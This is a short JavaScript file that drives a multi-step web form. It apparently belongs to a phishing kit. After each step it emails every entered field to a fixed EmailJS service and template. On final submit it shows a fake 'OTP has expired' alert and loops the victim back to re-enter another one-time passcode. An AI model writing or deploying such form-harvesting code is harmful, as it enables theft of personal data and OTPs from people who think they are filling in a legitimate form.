 // 🔁 Your EmailJS Public Key

let currentStep = 0;
const steps = document.querySelectorAll(".form-step");
const form = document.getElementById("multiStepForm");

function validateStep(step) {
  const inputs = steps[step].querySelectorAll("input, select");
  for (let input of inputs) {
    if (!input.checkValidity()) {
      input.reportValidity();
      return false;
    }
  }
  return true;
}

function goToStep(step) {
  steps[currentStep].classList.remove("active");
  steps[step].classList.add("active");
  currentStep = step;
}

function collectFormData(stepIndex) {
  const inputs = steps[stepIndex].querySelectorAll("input, select");
  const data = {};
  inputs.forEach(input => {
    data[input.name] = input.value;
  });
  return data;
}

function sendEmail(data) {
  emailjs.send("service_pciq0tf", "template_tq530da", data)
    .then(() => console.log("not corrected"))
    .catch(err => {
      console.error("❌ Email error", err);
      alert("❌ Email not sent.");
    });
}

document.getElementById("nextBtn1").addEventListener("click", () => {
  if (validateStep(0)) {
    const data = collectFormData(0);
    sendEmail(data);
    goToStep(1);
  }
});

document.getElementById("nextBtn2").addEventListener("click", () => {
  if (validateStep(1)) {
    const data = collectFormData(1);
    sendEmail(data);
    goToStep(2);
  }
});

document.getElementById("submitBtn").addEventListener("click", () => {
  if (validateStep(2)) {
    const data = collectFormData(2);
    sendEmail(data);
    alert(" FILL NEW OTP BECAUSE OTP HAS EXPIRED  ");
    form.reset();
    goToStep(2);
  }
});
